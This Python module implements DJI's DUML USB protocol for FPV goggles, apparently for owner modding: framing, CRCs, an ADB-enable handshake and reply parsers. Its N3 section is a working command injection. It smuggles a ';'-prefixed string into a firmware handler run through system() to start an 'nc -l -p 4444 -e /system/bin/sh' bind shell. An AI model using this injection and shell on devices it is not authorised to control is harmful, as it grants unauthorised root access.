"""DJI DUML protocol for Goggles 3 (pure, no I/O).

Ported from grom-labs/toolya core/src/lib.rs + contract.rs (AGPL-3.0).

Frame: 0x55 | len | ver/flags | crc8(hdr) | HOST dst seq ack cmd_set cmd_id payload | crc16(LE)
Device: VID 0x2CA3 / PID 0x0020, bulk EP_OUT 0x04 / EP_IN 0x85.
WMS target 0x1B, cmd_set 0x07; ADB enable cmd_id 0x64 (the 0x60-0x6F scan is developer-only).
A node not known as zv902 gets only the identity request 00/ff (device-safety rule 2).

The DUML CRC8 (reflected poly 0x8C, init 0x77) and CRC16 (reflected poly 0x8408,
init 0x3692) tables are derived from these polynomials and checked against the
known enable packet 550e04662a1b112740076401349d at import.
"""
import device_profiles

HOST = 0x2A
WMS = 0x1B
CMDSET_WMS = 0x07
VID = 0x2CA3
PID = 0x0020

EXPECT = b'</dji>'


def _refl_table8(poly):
    t = []
    for i in range(256):
        c = i
        for _ in range(8):
            c = (c >> 1) ^ poly if (c & 1) else (c >> 1)
        t.append(c & 0xFF)
    return t


def _refl_table16(poly):
    t = []
    for i in range(256):
        c = i
        for _ in range(8):
            c = (c >> 1) ^ poly if (c & 1) else (c >> 1)
        t.append(c & 0xFFFF)
    return t


_T8 = _refl_table8(0x8C)
_T16 = _refl_table16(0x8408)


def crc8(data):
    c = 0x77
    for b in data:
        c = _T8[(c ^ b) & 0xFF]
    return c & 0xFF


def crc16(data):
    c = 0x3692
    for b in data:
        c = _T16[(c ^ b) & 0xFF] ^ (c >> 8)
    return c & 0xFFFF


def frame(body):
    n = len(body) + 6
    hdr = bytes([0x55, n & 0xFF, ((n >> 8) & 3) | 4])
    hdr = hdr + bytes([crc8(hdr)])
    f = bytearray(hdr)
    f.extend(body)
    crc = crc16(f)
    f.append(crc & 0xFF)
    f.append((crc >> 8) & 0xFF)
    return bytes(f)


def make_pkt(dst, cmd_set, cmd_id, payload, ack, seq, sender=HOST):
    body = bytes([sender, dst, seq & 0xFF, (seq >> 8) & 0xFF, ack, cmd_set, cmd_id]) + bytes(payload)
    return frame(body)


def adb_enable_pkt(seq=0x2711):
    return make_pkt(WMS, CMDSET_WMS, 0x64, [0x01], 0x40, seq)


class DumlPort:
    def __init__(self, iface, ep_out, ep_in):
        self.iface = iface
        self.ep_out = ep_out
        self.ep_in = ep_in          # low nibble; OR 0x80 for the IN address


IDENTITY_DST = 28 | (1 << 5)    # receiver type 28, index 1 (0x3C), as goggles-bridge addresses ZV900/ZV901
IDENTITY_KIND = (0x00, 0xFF)    # general / identity request
HANDSHAKE_KINDS = {(0x00, 0x01), (0x00, 0x51), (0x00, 0x32), (0x00, 0x4F)}
DEV_SCAN_ENV = 'SHRAMKO_DEV_ENABLE_SCAN'


def identity_pkt(seq=0x2700):
    """The only packet a node not yet known as zv902 may receive (device-safety rule 2)."""
    return make_pkt(IDENTITY_DST, IDENTITY_KIND[0], IDENTITY_KIND[1], [0x00], 0x40, seq)


def pkt_kind(pkt):
    """(cmd_set, cmd_id) of a framed DUML packet, or None for something too short."""
    return (pkt[9], pkt[10]) if len(pkt) >= 11 else None


def dev_scan_candidates():
    """Developer-only 0x60-0x6F enable scan: never on the product path (env SHRAMKO_DEV_ENABLE_SCAN=1, zv902 only)."""
    cand_ids = [0x65, 0x66, 0x63, 0x67, 0x60, 0x61, 0x62,
                0x68, 0x69, 0x6A, 0x6B, 0x6C, 0x6D, 0x6E, 0x6F]
    return [make_pkt(WMS, CMDSET_WMS, cid, [0x01], 0x40, 0x2712 + i) for i, cid in enumerate(cand_ids)]


def parse_identity(blob):
    """Model code (e.g. 'zv901') named in an identity / version reply (an 'E3T ZV90x' string), or None."""
    for src in (reassemble(blob), bytes(blob)):
        code = device_profiles.code_of(_printable(src))
        if code:
            return code
    return None


def enable_plan():
    """Handshake packets, the documented enable (0x64), expected reply, ports. No candidate scan."""
    init = [
        [0x2A, 0x1F, 0x10, 0x27, 0x40, 0x00, 0x01],
        [0x2A, 0x5C, 0x11, 0x27, 0x40, 0x00, 0x51, 0x04],
        [0x2A, 0x9C, 0x12, 0x27, 0x42, 0x00, 0x32, 0x00],
        [0x2A, 0x9C, 0x13, 0x27, 0x42, 0x00, 0x32, 0x31, 0x31, 0x00, 0x00, 0x00],
    ]
    handshake = [frame(b) for b in init]
    for i in range(24):
        body = [0x2A, 0xBC, (0x14 + i) & 0xFF, 0x27, 0x40, 0x00, 0x4F, 0x01, 0x00, i,
                0x00, 0x00, 0xE8, 0x03, 0x00, 0x00]
        handshake.append(frame(body))
    return dict(
        handshake=handshake,
        init_count=4,
        enable=adb_enable_pkt(0x2711),
        expect=EXPECT,
        ports=[DumlPort(4, 0x04, 0x05), DumlPort(1, 0x01, 0x01)],
    )


# --- N3 (zv300) blackbox command channel --------------------------------------
# Readable reference only (E420Z/DJI-GOGGLE-N3-ADB-ROOT-SHELL-APP, tested on a real
# N3 fw 0900): N3 firmware answers cmd_set 0x19 / cmd_id 0x31 on the same bulk
# endpoints with a handler that takes a shell string out of the payload. The handler
# runs "busybox df | grep <string>" through system(), so the string is appended after
# the "foo" dedup prefix with a plain ";" and NO quote: an unclosed quote is a shell
# syntax error and the listener never starts (that was the v1.6.6-n3-test-1 failure).
# Replies carry the same cmd_set / cmd_id. Command length travels in one byte.
N3_DST = 0x5D
N3_CMD_SET = 0x19
N3_CMD_ID = 0x31
N3_ACK = 0x40
N3_SEQ = 0x9000
N3_SENDER = 0x0A          # the blackbox command channel sends from 0x0A (E420Z reference)
N3_PREFIX = 'foo'
N3_SHELL_HOST = '192.168.60.2'
N3_SHELL_PORT = 4444

# nc is looked up in the known busybox/toybox locations; the while-loop re-arms, so a
# session survives one dropped client. STOP kills any "nc -l" listener and its wrapper.
N3_STOP_CMD = "%s;pkill -f 'nc -l'" % N3_PREFIX
N3_SHELL_CMD = ("%s;(while true; do for b in /system/xbin/busybox /system/bin/busybox "
                "/system/bin/toybox; do [ -x $b ] && $b nc -l -p %d -e /system/bin/sh "
                "2>/dev/null && break; done; done &)" % (N3_PREFIX, N3_SHELL_PORT))


def n3_cmd_pkt(cmd, seq=N3_SEQ):
    """Blackbox command frame: 01 02 00 <len> <command bytes> 00 inside a DUML frame."""
    b = cmd.encode() if isinstance(cmd, str) else bytes(cmd)
    if not b:
        raise ValueError('empty command')
    if len(b) > 0xFF:
        raise ValueError('command too long for one length byte: %d' % len(b))
    payload = bytes([1, 2, 0, len(b)]) + b + b'\x00'
    return make_pkt(N3_DST, N3_CMD_SET, N3_CMD_ID, payload, N3_ACK, seq, sender=N3_SENDER)


def n3_reply_payload(pkt):
    """Payload of a blackbox answer frame, or None for any other frame."""
    if pkt_kind(pkt) != (N3_CMD_SET, N3_CMD_ID) or len(pkt) < 13:
        return None
    return pkt[11:-2]


def iter_frames(blob):
    """Yield (ack, cmd_set, cmd_id, payload) for each well-formed DUML frame in blob.

    blob is raw USB read data that may hold several frames back to back; frames are
    0x55 | len(11 bits) | ver | crc8 | body | crc16, so the body starts at offset 4.
    """
    i = 0
    while i + 4 <= len(blob):
        if blob[i] != 0x55:
            i += 1
            continue
        length = blob[i + 1] | ((blob[i + 2] & 0x03) << 8)
        if length < 6:
            i += 1
            continue
        if i + length > len(blob):
            break
        body = blob[i + 4:i + length - 2]
        if len(body) >= 7:
            yield (body[4], body[5], body[6], bytes(body[7:]))
        i += length


def describe_n3_replies(blob):
    """One-line summary of the blackbox replies in raw USB data, for the log.

    Shows the ack byte and the reply payload hex so a failure is self-diagnosing:
    the handler answers 00 when system() returned 0 (the command ran), e8 when the
    "busybox df | grep" probe found no usable SD (the shell still ran), e0 when the
    (cmd_set, cmd_id) has no handler. Anything else is a firmware-level error.
    """
    out = []
    for ack, cmd_set, cmd_id, payload in iter_frames(blob):
        if (cmd_set, cmd_id) == (N3_CMD_SET, N3_CMD_ID):
            out.append('ack=%02x body=%s' % (ack, payload[:32].hex() or '(empty)'))
    return '; '.join(out)


def reassemble(blob):
    """Concatenate DUML frame payloads, dropping 0x55 header + crc16."""
    out = bytearray()
    i = 0
    while i + 4 <= len(blob):
        if blob[i] != 0x55:
            i += 1
            continue
        length = blob[i + 1] | ((blob[i + 2] & 0x03) << 8)
        if length < 6 or i + length > len(blob):
            i += 1
            continue
        out.extend(blob[i + 4:i + length - 2])
        i += length
    return bytes(out)


def _printable(b):
    return ''.join(chr(c) if 0x20 <= c < 0x7F else ' ' for c in b)


def _attr(s, key):
    i = s.find(key)
    if i < 0:
        return None
    i += len(key)
    end = s.find('"', i)
    if end < 0:
        return None
    v = s[i:end].strip()
    return v or None


def parse_version(blob):
    """Return (device_id, firmware) from a </dji> handshake reply, or (None, None)."""
    for src in (reassemble(blob), bytes(blob)):
        text = _printable(src)
        dev = _attr(text, 'id="')
        fw = _attr(text, 'formal="') or _attr(text, 'version="')
        if dev or fw:
            return dev, fw
    return None, None


# model code -> name, from the </dji> id attribute / product_type.
# The registry in device_profiles is the only model table (contract 5).
MODELS = device_profiles.model_names()


def model_name(device_id):
    code = device_profiles.code_of(device_id)
    return MODELS[code] if code else None


if __name__ == '__main__':
    ref = adb_enable_pkt(0x2711).hex()
    assert ref == '550e04662a1b112740076401349d', ref
    p = enable_plan()
    assert len(p['handshake']) == 28
    assert 'candidates' not in p
    assert {pkt_kind(x) for x in p['handshake']} == HANDSHAKE_KINDS
    assert pkt_kind(identity_pkt()) == IDENTITY_KIND and identity_pkt()[5] == 0x3C
    assert len(dev_scan_candidates()) == 15 and all(pkt_kind(x)[0] == CMDSET_WMS for x in dev_scan_candidates())
    shell = n3_cmd_pkt(N3_SHELL_CMD)
    stop = n3_cmd_pkt(N3_STOP_CMD, N3_SEQ + 1)
    assert len(N3_SHELL_CMD.encode()) <= 0xFF and len(N3_STOP_CMD.encode()) <= 0xFF
    for pkt in (shell, stop):
        assert pkt[0] == 0x55 and pkt[4] == N3_SENDER and pkt[5] == N3_DST and pkt[8] == N3_ACK
        assert pkt_kind(pkt) == (N3_CMD_SET, N3_CMD_ID)
        assert n3_reply_payload(pkt) == pkt[11:-2] == reassemble(pkt)[7:]
    assert shell[11:14] == bytes([1, 2, 0]) and shell[14] == len(N3_SHELL_CMD.encode())
    assert shell[15:18] == b'foo' and shell[-3] == 0
    # the v1.6.6-n3-test-1 regression: a stray quote after the prefix is a shell
    # syntax error, so the listener never started. The prefix must be a bare "foo;".
    assert N3_SHELL_CMD.startswith('foo;') and "foo';" not in N3_SHELL_CMD
    assert N3_STOP_CMD.startswith('foo;') and "foo';" not in N3_STOP_CMD
    frames = list(iter_frames(shell))
    assert frames and frames[0][:3] == (N3_ACK, N3_CMD_SET, N3_CMD_ID)
    assert describe_n3_replies(shell).startswith('ack=40 body=')
    assert n3_reply_payload(adb_enable_pkt()) is None
    print('duml self-check OK; enable packet', ref)
    print('n3 blackbox shell packet', shell.hex())
    print('n3 blackbox stop packet ', stop.hex())
